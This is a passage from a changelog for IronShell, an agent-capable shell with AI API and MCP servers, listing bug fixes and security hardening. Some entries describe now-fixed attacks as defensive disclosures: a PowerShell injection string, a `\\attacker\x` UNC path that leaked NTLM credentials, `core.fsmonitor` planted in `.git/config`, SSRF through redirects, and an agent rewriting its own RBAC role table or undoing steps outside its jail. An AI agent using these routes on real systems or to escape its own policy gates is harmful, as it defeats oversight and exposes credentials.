  - The internal-address check covers `web_*`, `wget_download` and `web_websocket`, every redirect hop, IPv4-mapped and other embedded forms, and more reserved ranges, and connects only to the addresses it checked.
  - `aimodel` refuses a non-loopback bind without API keys and refuses `enable_tls`, checks the Host header, enforces its rate limit (60 requests a minute per client by default), checks download URLs and redirects, refuses unsafe model ids and listed file names, requires credentials for storage stats and provider validation, and prints no key material. Keys can come from stdin with `--api-key-stdin`.
  - The marketplace refuses unsafe names and versions and will not delete outside its cache. MD5 digests are refused, and packages need a matching SHA-256. Packages are not signed, so a digest detects corruption, not a compromised registry.
  - `file_replace`, `text_replace` and `str_replace_in_file` are journalled as writes, so `undo` reverts them.
  - `zip_extract` and `tar_extract` refuse archives declaring more than 4 GiB. In agent mode, `nc_listen` and `tcp_listen` refuse a non-loopback bind unless `IRONSHELL_ALLOW_REMOTE_BIND` is set. Redaction covers secret URL query keys, more token prefixes, and names ending in `_PAT`, `_CREDS`, `_CREDENTIALS` or `_AUTH`.
  - VS Code: a workspace can no longer choose the `ish` binary or turn on run-on-save in an untrusted folder, AI actions pass only the provider key they need and use `-c` (they passed `-e`, which `ish` rejects), and running a file no longer lets its name execute shell syntax.
  - CI actions are pinned to commit SHAs.
  - A write to a path that resolves outside `.ironshell`, such as `.ironshell/../notes.txt`, is no longer refused as an audit-directory write. Paths that resolve inside it stay refused.
  - The MCP `curl` tool maps its parameters to flags (`method` to `-X`, `headers` to `-H`, `data` to `--data-raw`, the URL after `--`), so ordinary calls work. It accepts only `http://` and `https://` URLs, and refuses `output` and headers that name a file.
- `undo` no longer destroys a file it cannot keep for `redo`. A file changed after the step and now over the 8 MiB capture limit, or past the session's capture budget, was overwritten or deleted with no copy kept. Now it is left alone, the step stays in the journal, and the reply says to move the file away to undo the step.
- A failed undo keeps its step. It used to drop the step before restoring, which discarded the only saved copy of the prior contents; now the step stays in the journal and the undo stops there rather than undoing older steps past it, so it can be retried. The same holds for redo.
- `ish -b` reports a failed write to stdout and exits nonzero; a closed pipe stays silent.
- A failed run's error now names output it could not remove, such as a private key or decrypted plaintext, so the caller knows the file is still on disk.
- `journal_clear` and `session_end` report a journal directory they could not remove.
  They said the steps could no longer be undone while a later process would load
  them. Failing to forget one undone step or the redo stack logs a warning.
- On Unix the undo journal and the transaction backups hold prior file contents, so they are now private to the user: 0700 directories and 0600 files. An undo entry that cannot be persisted privately is not written, and a warning is logged (the entry is then not kept past this process). A rollback reports a file whose mode it could not restore, instead of reporting success. A failed automatic checkpoint save is logged rather than dropped silently.

- `aimodel remove` reports a model it could not delete. The index entry stays so the
  removal can be retried, instead of an orphaned file being reported as removed.
  Removing an alias that is not stored (`aimodel alias remove`) is an error, not a
  success. `aimodel server --daemon` waits for the daemon to accept connections
  before it reports it started, refuses a port that is already in use, and fails
  if the daemon exits during startup.
- The Agent API answers a malformed `steps` in `POST /api/v1/orchestration/workflows`
  with 400 and stores nothing, instead of an empty workflow with 201. Its
  `POST /api/v1/marketplace/publish` answers 202 with `"stored": false`, because it
  only announces the agent on the agents channel. A marketplace search whose
  registry failed still answers from local agents, with the error in `registry_error`.
- A transaction rollback that cannot clear a directory it is restoring reports the
  failure. It restored the rest and answered success, leaving behind files the
  transaction had added.
- `config_set` says when a key is stored but not applied. Its reply ends with `(not applied: ...)` for the nine keys the shell saves but nothing reads yet, instead of implying that `ai()` will use a new `ai.default_model`.
- `db_sqlite_backup` of an absent database is `E_NOT_FOUND`. sqlite3 created the
  source and wrote an empty backup, and the builtin answered true. `:memory:` is
  `E_BAD_ARG`, and `db_sqlite_to_csv` no longer creates a database it was asked
  to read.
- `db_json_to_sqlite` no longer answers true after dropping data. A row that is
  not an object, or has a key the first row lacks, and invalid JSON are `E_BAD_ARG`
  before anything is written; a nested value is stored as JSON text, not NULL.
- `a2ui_notify` also returns `ui_attached`, and the a2ui docs say `true` means
  queued, not displayed. `rbac_session` over a poisoned lock is an error rather
  than "anonymous". The no-op `ai::configure_mcp_cache_ttl` is gone.
- With `IRONSHELL_AUDIT_REQUIRED` set, a poisoned audit lock is an error. The
  entry was skipped silently, while `audit_log` said "logged" and `apply` said
  "applied".
- A child the shell starts keeps only the `IRONSHELL_*` settings that confine a shell (mode, policy, workspace, limits, allowlist, audit). Credentials, AI routing and opt-outs such as `IRONSHELL_APPROVE` and `IRONSHELL_REDACT=off` are removed at the shared process runners, so a builtin's child cannot read `IRONSHELL_API_KEY`, and in agent mode every child carries `IRONSHELL_MODE=agent`, so an `ish` it starts stays gated.
- The Agent API schema can be narrowed. `GET /api/v1/schema` and `GET /api/v1/schema/:format` take `module` (for example `file`) and `q` (a case-insensitive substring of name or description), as does the `schema` action; the filter is applied before any provider format is built, so all of them shrink. An unknown module is a 400 with `E_BAD_ARG` and `did_you_mean`. The schema cache is keyed by the filter, so a filtered answer is never served for an unfiltered request. `ish agent schema` gains `--module` and `--q`.
- The handle store no longer lists its session directory on every `put`. A 4,000-put session fell from 33.7 s to 2.8 to 4.3 s (two runs after the change). The count and highest id are kept between puts and re-read only when the directory's mtime moves (another process wrote or removed a handle) or when the count is within 64 of the cap, so the limit holds against a second writer.
- `proc_wait` reaps a child that ended before the call. On macOS, which does not
  list zombies, it answered true and left the zombie behind.
- Agent API pipelines no longer build code from a step's `select` and `predicate` as raw text. A `select` must be a field name, and a `predicate` must be one expression; anything else is refused with `E_BAD_ARG` naming the value, so a crafted field or predicate cannot run a write or any other effect. A predicate that is valid still runs under the same effect gate as `/api/v1/eval`. Agent API responses also carry the structured error's `code` and `hint` as `code` and `hint` fields, omitted when there is none; `error` is unchanged.
- A marketplace that is down is a network failure, not a missing plugin. A
  `marketplace install` that could not reach a marketplace reported
  `E_NOT_FOUND`; it now reports the new `E_NETWORK` (exit 69, retryable), and
  `E_NOT_FOUND` is only a real 404 or an index that does not list the agent or
  plugin. Desktop dialogs (zenity and osascript) are bounded at 300 s, and the
  child is killed at the deadline with `E_BUDGET_EXCEEDED`; they used to wait
  forever. Redirects from the marketplace, plugin and workflow HTTP clients are
  followed by hand, with each hop judged by the redirect guard and the same
  10-hop ceiling as `web_curl`, instead of reqwest following them unchecked.
- Agent API `call` requests no longer drop named arguments. Each name is
  mapped to the builtin's declared parameter at its position, and a name
  that is not a parameter is refused with an error listing the valid ones.
  Strings are written as literals that cannot run as code, `${...}` included.
  A parse error is returned as its structured `E_PARSE` JSON, without a
  `Parse error:` prefix, and the schema is built once per format and
  environment rather than on every request.
- The system readers now answer one shape on every OS. `sys_boot_time` is
  UTC ISO 8601 to the second everywhere; it was local time with an offset on
  Windows and raw `sysctl` text on macOS. `sys_load_avg` is refused on
  Windows, which has no load average, instead of reporting processor load as
  one. `sys_info` gives every key, with null and a `missing` list for any
  field it cannot read. `net_stats` returns records parsed from `netstat -s`
  instead of text, and `platform_gpus` reads AMD cards from `rocm-smi` into
  the NVIDIA record shape instead of a raw text field.
- The Python SDK silently dropped `Agent(system_prompt=...)`, since the agent
  builtin has no such option, and `PipelineBuilder` wrote strings with
  `json.dumps`, so non-ASCII text went out as `\uXXXX` escapes the lexer does
  not decode. An agent system prompt now raises `ValueError`, pipeline strings
  are written as themselves, and `__all__` and `__version__` now match the
  package and its pyproject.toml.
- In agent mode the Agent API and the MCP server returned records and scalars
  unredacted, so a password that `ish --agent -c` hid came back in the clear
  over HTTP or MCP. Both now redact as the CLI does (`IRONSHELL_REDACT=off`
  still opts out).
- `podman_ps` and `podman_images` were classed `Exec` while their docker
  twins are `ReadLocal`, and `podman_rm` was `Exec` where `docker_rm` is
  `Destructive` and guards itself. The podman builtins now carry the same
  effect classes, and `podman_rm` runs the same policy guard as `docker_rm`.
  `ontology_describe` on an unknown name now suggests the nearest real
  builtins, in its `error` text and a new `did_you_mean` field.
- `--deterministic` (`IRONSHELL_DETERMINISTIC`) was honoured by `ish -c` only.
  Agent API responses ignored it, so in agent mode an array result came back
  as AECON text rather than canonical JSON, and MCP tool results ignored it
  too. Under the flag both now render canonically, as `ish -c` does, and
  run-dependent metadata keys are dropped. Without the flag, output is
  unchanged.
- `web_fetch`, `web_json_get`, `web_scrape`, `web_download`, `web_headers`,
  `web_cookies`, `web_check_url` and `wget_download` let curl follow
  redirects, so only the first URL met the egress allowlist and the SSRF
  check. A host on `IRONSHELL_NET_ALLOW` could redirect the request anywhere,
  including onto this machine. The shell now follows each redirect itself:
  every hop must be http or https, must be on the allowlist, and may not move
  from a public address to a local or private one. A refused hop is
  `E_POLICY_DENY` and is never requested.
- `apply` and `zip_extract`/`tar_extract` wrote paths the guard never saw, so
  a plan or an archive member could overwrite the audit log, the RBAC config,
  or (in agent mode) `.git/config`. Each path, archive member and link target
  is now checked before anything is written.
- `ish ai serve` left its state-changing routes open on a default server.
  `POST /v1/models/:id/download`, `POST /v1/models/:id/convert`,
  `DELETE /v1/models/:id` and `POST /v1/storage/cleanup` checked no API key
  unless `require_api_key` was set, and that is off by default. A web page
  could reach them on 127.0.0.1, since a simple cross-origin POST needs no
  preflight. They now return 403 unless the request carries
  `X-IronShell-Client: 1`. The header forces a CORS preflight that the server
  never approves, so a browser page cannot send it, while curl and the CLI can.
  When `api_keys` is set, these routes need a valid bearer token instead.
- `IRONSHELL_MODE=Agent` was human mode for the effect gate but agent mode
  for plugins. Mode and policy values are now trimmed and case-insensitive,
  and `--policy` rejects unknown values.
- PowerShell also ends a single-quoted string at the typographic quotes
  U+2018 to U+201B, and `ps_quote` doubled only `'`. A service name such as
  `svc’; Write-Output INJECTED; ’` passed to `svc_status`, which needs no
  approval, ran the text after the quote. All five quote characters are now
  doubled.
- An agent could write `core.fsmonitor` into `.git/config` and then call
  `git_status` or `git_diff`, which need no approval and ran the program it
  named. In agent mode, writes inside any `.git` directory are now refused.
  Every git builtin also runs with `core.fsmonitor=false`, and the diff
  builtins pass `--no-ext-diff`, so a repository that arrives already planted
  is covered too.
- `ish --agent --deterministic` printed secrets that `ish --agent` redacted.
  Deterministic output is now redacted in agent mode as well.
- The Agent API's `/api/v1/builtins` and `/api/v1/builtins/:name` knew only
  16 builtins. They now cover the whole catalogue, and a misspelled name
  returns `E_UNKNOWN_BUILTIN` with `did_you_mean`.
- `GET /api/v1/schema/:format` answered an unknown format with the ontology
  and status 200. It now returns 400 with the list of supported formats.
  `lmstudio`, which the documentation listed, is now accepted.
- An agent step whose program is not installed now fails with
  `E_TOOL_MISSING`, as other tool runners do.

- On Windows, the central guard reached other machines before deciding
  anything. For an effect it enforces centrally (Network among them), it asked
  whether each string argument existed on disk, and the journal and the egress
  allowlist asked the same; a string beginning with two slashes or backslashes
  is a UNC path there, so `exists()` opened an SMB session to the named host.
  `web_xpath("...", "//p/text()")` stalled 48 s, and an argument such as
  `\\attacker\x` offered the machine's NTLM credentials to that host, even
  under an egress allowlist that excluded it. Remote shares and device paths are
  no longer probed: the guard and the journal treat them as not a local path,
  and the egress check judges them as destinations.
- On Windows, `gui_focus_window`, `gui_minimize_window`, `gui_maximize_window`,
  `gui_close_window`, `gui_move_window` and `gui_resize_window` never found a
  window by its title. PowerShell passes `$null` to a .NET string parameter as
  `""`, so `FindWindow` looked for a window class named "" and answered no
  window; every call by title was `E_NOT_FOUND`. They now pass
  `[NullString]::Value`. A disposable-runner run of `gui_screenshot_window`,
  which shared the pattern, found it.
- Dependencies with advisories published 2026-10: quinn-proto 0.11.19,
  rustls 0.23.46, rustls-webpki 0.103.16, webpki-roots and webpki-root-certs
  1.0.11, tokio 1.51.6, event-listener 5.4.2, memmap2 0.9.12, and zip 9.1.3
  for the archive builtins. Two older zip copies remain, read without
  `extract()`: a build dependency of utoipa-swagger-ui and the optional
  candle backend. Their three extract advisories are ignored in deny.toml and
  .cargo/audit.toml, with the reason, until both move to zip 9.
- On Apple Silicon, `sys_cpu_info` leaves out `mhz` and `sys_cpu_freq` is
  null: `hw.cpufrequency` does not exist there, and both were `E_BAD_STATE`.
- `net_ports` on macOS missed every listener: netstat writes `addr.port`,
  and the parser looked for `:port`.

- **Local inference builds and keeps its models**: the `candle` and `onnx`
  features did not compile. Each `ai_local_*` call also built new backends,
  so a model loaded by `ai_local_load` was gone by the next call. candle fed
  each generated token one position late, and token id 2 ended generation in
  any vocabulary. The ONNX backend's `generate` answered "[generated 1
  token(s)]" from one forward pass over Unicode code points, and its `embed`
  used code points as token ids and a zero vector on failure. Now `embed`
  uses the model's `tokenizer.json` and real pooling, ONNX `generate` is
  `E_UNIMPLEMENTED`, `max_tokens` over 4096 is refused, and `ort` is pinned
  exactly. Checked with all-MiniLM-L6-v2 (ONNX) and SmolLM2-135M (GGUF).
  candle now refuses (`E_UNIMPLEMENTED`) what it had guessed at: an
  architecture other than llama, mistral, phi2 or phi3 (it had loaded as
  Llama), safetensors files and GGUF embeddings (embed had averaged
  input-embedding rows). A Mistral GGUF must carry its size keys, the
  tokenizer is read only from the model's directory, and `ai_local_load` keeps
  a backend's error code.

- **`tar_extract` checks link targets in bzip2, xz and zstd tars**: these were
  listed with `tar -tf`, which gives names only, so a symlink pointing outside
  the destination was left to tar's own protection. The stream now goes
  through its decompressor into the in-process reader, as gzip does, under
  the tool deadline, and a corrupt stream is `E_TOOL_FAILED`. Where the
  decompressor is not installed (bsdtar has these built in), the names-only
  check remains.

- **`ish -b` sorts by bytes when the named locale is missing**: glibc's `ls`
  and `sort` fall back to byte order when `LANG` names a locale the host never
  generated, but the in-process POSIX `ls`, `sort` and glob expansion kept
  sorting as that locale would. On Linux the collation is now used only when
  `newlocale` can load it. Found by E6, which scored 29 of 32 on a host with
  `LANG=en_US.UTF-8` and no such locale; 32 of 32 after.

- **A link to the audit log no longer gets writes through** (security): the
  guard's audit check compared the path as written, so a symlink in the
  workspace whose target was the audit log passed it, and `file_write`,
  `file_append`, `file_replace`, `file_patch`, `file_insert` and `save_json`
  then changed the log's bytes, and `fs_chmod` its mode. The check now also
  compares the path with symlinks resolved and, on Unix, the file's device
  and inode, so a hard link is caught too. All 23 file writers are pinned in
  `tests/audit_alias_contracts.rs` (Unix). On Windows a symlink needs
  privilege, and hard-link identity is not compared there yet.
- **`workflow_execute(id, {wait: false})`** starts a run in the background and
  answers `{id, status}` at once; the same caller can then follow it with
  `workflow_status` and stop it with `workflow_cancel`. The plain call still
  waits for the run to end.
- **`proc_spawn` takes a deadline**: `proc_spawn(cmd, args..., {timeout_ms: N})`
  stops the process and its tree if it is still running N ms later (its own
  process group on Unix, SIGTERM then SIGKILL; `taskkill /T` on Windows). A
  reused pid is never signalled, and `proc_wait` still reports the exit.
  Without the option nothing changes.
- **Leftover processes on Windows are stopped as on Unix**: a command run with
  a time limit is put in a job object, so a background process it started that
  still holds its output open is killed when the command ends, and a timeout
  reaches processes whose parent has already exited.
- **`ssh_tunnel` can be stopped**: it answers the ssh pid, and
  `proc_kill(pid)` ends the tunnel. ssh now runs in the foreground and the
  call returns once the forward is listening. A local port already in use is
  refused (`E_BAD_ARG`) before ssh starts. Before, ssh forked itself into the
  background and nothing could find it again.
- **`tmux_kill(session)`** ends a session that `tmux_new` started.
- **tmux calls name the session exactly**: tmux resolves `-t work` to a
  session called `workshop` when there is no `work`, so `tmux_send` could
  type into, and `tmux_attach` attach to, a session the caller did not name.
  `tmux_kill`, `tmux_attach` and `tmux_send` now match the name exactly.
- **The HTTP servers shut down cleanly**: `ish agent serve`, the MCP server and
  the AI model API server stop accepting on Ctrl-C (or SIGTERM on Unix), let
  open requests finish, and close what is still open after 10 seconds, so an
  SSE stream cannot keep the process alive. Before, a request in flight was
  cut off mid-response.
- **`proc_kill` can stop a whole tree**: `proc_kill(pid, signal, {tree: true})`
  reads the target's descendants before signalling anything, then signals
  them deepest first and the target last (`taskkill /T` on Windows), and
  answers which pids it signalled as `killed`. A tree that holds this shell,
  or more than 4,096 descendants, is refused with nothing sent. Without the
  option, `proc_kill` signals one process, as before.
- **A poisoned internal lock is `E_BAD_STATE`, not `E_UNKNOWN`**: the 78
  builtins that read shared state through a lock now say which state an
  earlier panic left unusable and that the shell must be restarted. The
  uncoded-error ceiling falls from 86 to 8.
- **Windows hardware answers are true on a real host** (found by running
  them on a two-GPU desktop with a UPS): `hw_gpu` reported 4 GiB for a 24 GiB
  card, because `Win32_VideoController.AdapterRAM` is 32-bit; it now reads the
  driver's 64-bit size, and `platform_gpus` uses the same probe instead of
  `wmic`, which current Windows 11 does not ship. `hw_battery` reported a UPS
  on mains power as `charging`; Win32_Battery status 2 is now `ac`, the other
  documented codes are mapped, and the record names the device.
  `platform_gpu_memory` summed only the first GPU; it now totals every GPU and
  says how many (`devices`). `monitor_uptime`, `monitor_nmon`,
  `monitor_glances` and `monitor_health_check` gave a load average of 0.0 on
  Windows, which has none; those fields are now null there. `sys_load_avg`'s
  documentation now says that on Windows its three values are the current
  processor load as a fraction.
- **A hard link to a protected file is refused on Windows too**: the audit
  log and governance-file checks compare the volume serial and file index, as
  they compare device and inode on Unix
  (`tests/audit_hardlink_windows.rs`).
- **Waits end when they should**: `sleep` no longer outlasts the evaluation
  deadline; it sleeps what is left and answers `E_BUDGET_EXCEEDED`.
  `net_scan` bounds each connect, so no thread outlives the call. The result
  handle store holds at most 4,096 handles and refuses the next with
  `E_BUDGET_EXCEEDED` instead of growing; an over-budget result at the cap is
  not sent, and the refusal says so. `workflow_cancel` now stops a running
  workflow at the next step or wait slice and leaves it `Cancelled` (it was
  overwritten with `Completed`); `workflow_pause` takes effect at step
  boundaries; a `Delay` or timeout over one hour is refused before any step
  runs, and `WaitForEvent` without a timeout gives up after one hour.
- **The Agent API releases what a connection held**: WebSocket subscriptions
  stop on unsubscribe and on disconnect (they ran until a later broadcast
  failed), a lagging subscriber skips missed messages instead of ending, and
  channels with no subscriber are removed. Streaming and WebSocket evaluation
  run off the async workers under the evaluation deadline, and the server
  handles at most 64 requests at once.
- **The RBAC config and the audit key file cannot be written by a guarded
  builtin** (security): `ish` loads `IRONSHELL_RBAC_CONFIG` (else
  `<workspace>/.ironshell/rbac.toml`) at startup, and the SDK starts one process
  per call, so a jailed `file_write` to it governed the next call. `.ish` was
  covered only while the audit log lived in it; with `IRONSHELL_AUDIT_LOG`
  elsewhere, an agent could write itself a role table. The config, its
  default `.ironshell` directory and the file named by `IRONSHELL_AUDIT_KEY_FILE` are
  now refused with `E_OUTSIDE_WORKSPACE`, aliases included
  (`tests/governance_file_contracts.rs`, which failed before the fix).
- **A symlink refused for lack of privilege is `E_OS_DENIED`** (Windows):
  `ERROR_PRIVILEGE_NOT_HELD` (1314), which `fs_symlink` meets without
  Developer Mode, is not `PermissionDenied` to std, so it came back as
  `E_IO`. It is now `E_OS_DENIED`, and the message keeps the OS text. The
  file builtins are pinned against the read-only attribute in
  `tests/windows_readonly_contracts.rs`: writes, appends, patches, copies and
  `touch` are refused with `E_OS_DENIED` and leave the file and no temporary
  behind; `rm` removes a read-only file; `fs_chmod` maps only owner-write.
- **Failed platform and screen probes are refused**: `sys_kernel`,
  `platform_kernel`, `platform_os_version`, `platform_build`,
  `platform_machine_id` and `screen_list` did not read their tool's exit
  status, so a failed `uname`, `ver`, `sw_vers`, `ioreg` or `screen` answered
  with an empty string, `"unknown"` or `[]`. They now refuse with
  `E_TOOL_FAILED`, the exit code and stderr. `platform_os_version` still falls
  through its sources in order and refuses only when every one has failed.
  On Windows, kernel, build and machine id no longer use `wmic`, which current
  Windows 11 installs no longer include, so on such a host these builtins had
  answered `"unknown"`. GNU screen's "No Sockets found" stays an empty list.
  `platform_snapshot` and `platform_system_libs` do the same: a failed
  `uname`, `ver`, `ldd`, `strings` or `xcrun` is refused, not left out of the
  record. musl's `ldd`, a missing Xcode and a missing `cl` still mean "not
  installed". `platform_snapshot` reads the hostname in-process, and
  `platform_system_libs` looks for libstdc++ in the aarch64, lib64 and plain
  lib directories as well as the x86_64 Debian one.
- **A package that matches nothing is not a failed tool**: `pkg_info`,
  `pkg_files`, `pkg_owner`, `pkg_deps` and `pkg_rdeps` return `E_NOT_FOUND`
  for each package manager's own "nothing matched" exit (dpkg's exit 1,
  apt-cache's "No packages found", pacman's "was not found" and "No package
  owns", and the dnf and brew messages), and `pkg_search` answers it with an
  empty list. Any other non-zero exit is still `E_TOOL_FAILED`. The message
  rules are English only, so a localised message is reported as a failed tool,
  with its stderr.
- **`proc_exists` sees other users' processes**: on Unix it ran `kill -0`,
  whose "operation not permitted" made init and every process of another
  user read as gone. It now asks the process table in process.
- **Probes that failed no longer answer 0, false or nothing**:
  - `platform_has_network` bound a loopback socket, which succeeds offline,
    and `platform_capabilities` hard-coded `has_network: true`. Both now ask
    whether an interface has a routable address.
  - `sys_uptime` answered 0 seconds, `sys_load_avg` 0.0, `sys_cpu_info` 0
    cores and 0 MHz, and `sys_groups` no groups when their source could not
    be read or parsed. A malformed uid or gid in `sys_users` and `sys_groups`
    read as 0, root. Each is now a coded error. A field the platform does not
    report, such as the model name on ARM, is left out instead.
  - `platform_cpu`, `platform_disks`, `platform_gpus` and
    `platform_gpu_memory` refuse a probe that ran and failed. A GPU tool that
    is not installed still answers no GPUs. `platform_has_admin` refuses when
    `net session` cannot be run, rather than answering "not admin".
  - `platform_db_list` refuses a corrupt store rather than listing it empty.
  - `project_version` answered "0.0.0" and `project_name` "unknown" with no
    manifest. They now read Cargo.toml or package.json, or refuse.
    `project_dependencies` refuses a missing Cargo.toml.
- **A walk that could not read part of its tree refuses**: `find`, `fs_walk`,
  `fs_tree`, `fs_du`, `project_loc`, `project_size` and the `search_*`
  builtins skipped an unreadable directory and returned the rest as the whole
  answer. A missing root was an empty listing, or 0 bytes. Each now refuses
  with the first path it could not read. An entry removed during the walk is
  still skipped. `project_loc` counts non-UTF-8 sources instead of counting
  them as 0 lines.
- **A missing path is told from one that could not be checked**: `fs_stat`,
  `fs_lstat`, `fs_realpath`, `file_exists`, `project_readme`,
  `project_license`, `project_gitignore` and `docs_changelog` answered null or
  false for any error, so a denied stat read as "no such path". Only a path
  that does not exist keeps that answer. That includes one under a regular
  file, which `test -e` also reads as absent. Anything else is `E_FS`.
  README-style readers return non-UTF-8 text lossily instead of null.
  `project_structure`, `project_languages`, `project_test_files` and
  `docs_search` refuse an unreadable directory instead of leaving it out.
- **More quiet fallbacks refused**:
  - `project_root` answered the current directory when git failed. It now
    refuses, with `E_NOT_FOUND` outside a repository.
  - `env` and `env_var` read a set but non-UTF-8 variable as unset, and
    `env_shell` answered `""` with no shell variable.
  - `ssh_config` turned a malformed `Port` into 22.
  - `tar_entries` listed an unreadable header as an empty path of size 0.
  - Tool runs reported `exit_code` 0 for a process killed by a signal; it is
    now null.
  - The workspace and marketplace builtins recorded the user "unknown" when
    `$USER` was unset. They now ask `whoami`.
- **Failed net, tmux, GPU and SDK probes refuse**:
  - Windows adapter counters and socket ports read a missing value as 0.
  - `tmux_list` read a socket permission error as no sessions.
  - `platform_cuda_version` and `platform_sdk_version` recorded `nvcc`,
    `hipcc`, `nvidia-smi`, `dotnet` and `xcrun` output without checking its
    exit status. A tool that is not installed still reads as absent.
  - `hw_gpu` on macOS, `hw_battery` on Linux, `svc_list` on macOS and
    `pkg_sources` answered null, 0% or `[]` for a failed probe.
- **Reads, ranges and walks are bounded**:
  - `grep`, `wc`, `get_content`, `file_patch`, `file_insert`, the `code_*`
    parsers, the database import builtins, `ssh_config`, `ssh_copy_id` and
    `logrotate_run` read any file a caller named in full. They now stop at
    `max_file_size_mb` (100 MiB by default) with `E_BUDGET_EXCEEDED`. The
    existing size check failed with no code at all.
  - `range` built every element it was asked for, so `range(0, 1e12)` tried
    to allocate a trillion values, and a large step could overflow. More than
    10,000,000 elements is now `E_BUDGET_EXCEEDED`, refused before anything
    is allocated.
  - `find`, `get_files`, `fs_walk`, `fs_tree`, the glob behind
    `fs_glob`/`ls`/`cat`, and the POSIX-subset `find` and `grep -r` stop at
    1,000,000 entries and say so, instead of returning a partial list as
    the whole.
  - Binary inputs (`ai` image, audio and video files, `crypto_hash_file`,
    `strings_extract`, `clipboard_set_image`) and the project text readers
    are held to the same file limit.
  - AI provider, plugin and workflow HTTP responses were buffered whole,
    with no limit. They now stop at 32 MiB with `E_BUDGET_EXCEEDED`; model
    downloads still stream to disk.
- **A rollback undoes every file change it allows**: `file_patch`,
  `file_replace`, `file_insert`, `file_move`, `save_json`, `session_export`,
  `platform_db_export`, `touch`, `git_ignore`, `gui_screenshot_window`, the
  zip and gzip writers changed files inside a transaction without recording
  them, so `tx_rollback` left their changes in place. They are recorded now,
  and `zip_extract` and `tar_extract`, whose output cannot be undone, are
  refused inside a transaction. `tests/tx_coverage_ratchet.rs` requires every
  writer to do one or the other.
- **A rollback that could not restore says so**: on a mount where a
  non-owner cannot set permissions (WSL's `/mnt/c`, many network shares),
  the transaction's backup copy failed, no backup was kept, and
  `tx_rollback` restored nothing while reporting `rolled_back: true`.
  Backups now copy the content regardless, and a change that cannot be put
  back is `E_IO` naming the path, with the journal kept for recovery.
  `try_repair` reports `restore_error` and is then not retryable.
- **A rollback puts back timestamps, and `apply` checks before it acts**:
  rolling back a `touch` restored the file but left its new modified time;
  the backup now records modified and accessed times and restores them.
  `apply` ran each op's workspace check just before that op, so a plan
  refused at its third op had already written the first two; every op is now
  checked before the transaction opens, a copy or move onto its own source
  is refused, relative paths are resolved once, and `write` is atomic.
  `session_export` and `platform_db_export` replace an existing file
  atomically too.
- **Archives cannot write outside their destination**: `zip_extract` and
  `tar_extract` now list every entry first and refuse the whole archive with
  `E_POLICY_DENY` if any name is absolute or climbs out with `..`, or any
  symlink or hard link points outside. A bzip2, xz or zstd tar has its member
  names checked through `tar -tf`; its link targets are left to tar's own
  protection.
- **No HTTP request waits forever**: an OpenAI-compatible completion, the
  marketplace registry calls and the TUI's registry announcement had no
  timeout. They connect within 10 s and finish within 120 s (completions,
  downloads) or 30 s. `file_patch` refuses more than 10,000 patches in one
  call, as `file_edit` does.
  Marketplace replies stop at 32 MiB and package downloads at the file
  limit. Setting the clipboard on macOS or Linux stops a helper that has
  not finished after 120 s, instead of waiting on it forever.
- **More errors carry a code**: `ls` directory and metadata failures,
  `save_json` (which now writes atomically) and an unknown provider in
  `ai_set_default`, and a transaction whose journal directory cannot be
  made, no longer reach callers as `E_UNKNOWN`.
  A program that is not installed is `E_TOOL_MISSING` even when a
  `PATH` directory could not be searched; it was reported as a tool that
  exists but could not be run.
- **`touch` works on a directory, and `ls` lists a dangling symlink**:
  `touch` opened its path to append, which a directory refuses, and a
  rollback could not restore a directory's times for the same reason. One
  dangling symlink made `ls` fail for the whole directory.
- **Atomic writes keep the file's mode and survive a crash**: overwriting a
  file through `file_write`, `file_patch`, `file_edit`, `sed` and the rest
  replaced its permissions (an executable script lost its execute bit), did
  not flush the data before the rename, and turned a symlink into a regular
  file. The mode is kept, the data is synced, and a symlink's target is
  updated in place. `gzip` no longer races between checking and creating its
  output.
- **More bounds**: a glob stops gathering at 1,000,000 matches instead of
  collecting everything before the check; `docs_search` reads each file
  under the file limit; an AI or MCP response that could not be read is an
  error, not an empty model or tool list.
- **Bad input is `E_BAD_ARG`, not `E_UNKNOWN`**: nineteen caller-input errors
  (a `where` predicate that is not Bool, a lambda called with the wrong number
  of arguments, non-numeric `sum`/`avg` input, plan ops, `find` predicates,
  and others) carried no code. `tests/uncoded_error_ratchet.rs` holds the
  remaining 89, lock and environment faults, to a ceiling that can only fall.
  `project_root` without git installed reports git as missing, not "no
  project root".
- **`svc_list` and the network records refuse a failed probe**:
  - On Windows and Linux, a failed `Get-Service` or `systemctl` run, or output
    that does not parse, answered `[]`, which reads as no services. A Windows
    service without a name was dropped from the list.
  - Network records read a missing name, address or interface as `""`; they
    are now refused. A MAC, status, speed or description the tool does not
    report is left out of the record rather than set to `""`, on macOS too.
  - A Windows socket with a missing or non-numeric state read as `UNKNOWN`.
- **`apply` reports a failed rollback**: when its rollback failed it still
  said `rolled_back: true`. It now says false, with the rollback's error, and
  a failed commit is reported as a failure.
- **`alert_list` can fire disk alerts**: with no measurable disks, disk use
  read as 0%, so a disk rule never triggered. That is now an error, raised
  only when a disk rule exists.
- **JSON floats read back exactly**: serde_json's default float parser is not
  always correctly rounded, so `from_json` and the other JSON readers could
  return a float one bit off what was written (0.22714707115665078 came back
  as 0.2271470711566508). Populations, which keep their individuals as JSON,
  drifted the same way, and a zero-generation `evolve` could return a
  population unequal to its input. serde_json's `float_roundtrip` feature is
  now enabled.

- **Homebrew install instructions**: the README and website said
  `brew install nervosys/tap/ironshell`, but no `nervosys/homebrew-tap`
  repository exists, so that command could not work. The formula lives in this
  repository, and the instructions now tap it by URL: `brew tap nervosys/aethershell https://github.com/nervosys/AetherShell`, then
  `brew install nervosys/aethershell/ironshell`.
- Security: in agent mode, `undo`, `rewind`, `session_undo` and `session_redo`
  could rewrite or delete a file outside the workspace. The journal persists
  per working directory, so a step recorded in human mode was replayed by a
  later agent-mode session, and undo has no path argument for the central jail
  to check. A recorded path outside an enforced jail is now left alone and
  reported, and the step stays in the journal for a human-mode rewind.
- Effect classifications that fell through to `Pure`:
  - `undo`, `rewind`, `session_undo`, `session_redo`, `journal_clear` and
    `session_end` are `WriteLocal`.
  - `ai_detect`, `ai_local_generate` and the `ai-backends` spelling are
    `Network`.
  - `ai_gpu_memory`, `ai_model_fits` and `ai_local_load` are `ReadLocal`.
  - `ai_supported_conversions` is `Exec`, as `vault_conversions` is.
- The fallback builtins outside the dispatch table had no Signatures, so
  surplus or mistyped arguments reached their bodies, which often ignored them.
  `journal_clear("a")` cleared the whole journal. Declared now:
  - the ai_*/vault_* family;
  - `journal_clear`, `undo`/`rewind`, `handle`, `agent` and `swarm`;
  - `foreach-object`, `select-object` and `measure-object`.
  The bodies were fixed along the way: wrapping casts, silently defaulted
  options, uncoded errors, and nvidia-smi absence read as zero GPUs.
  - `agent` and `swarm` now refuse unknown config keys, and tool names that
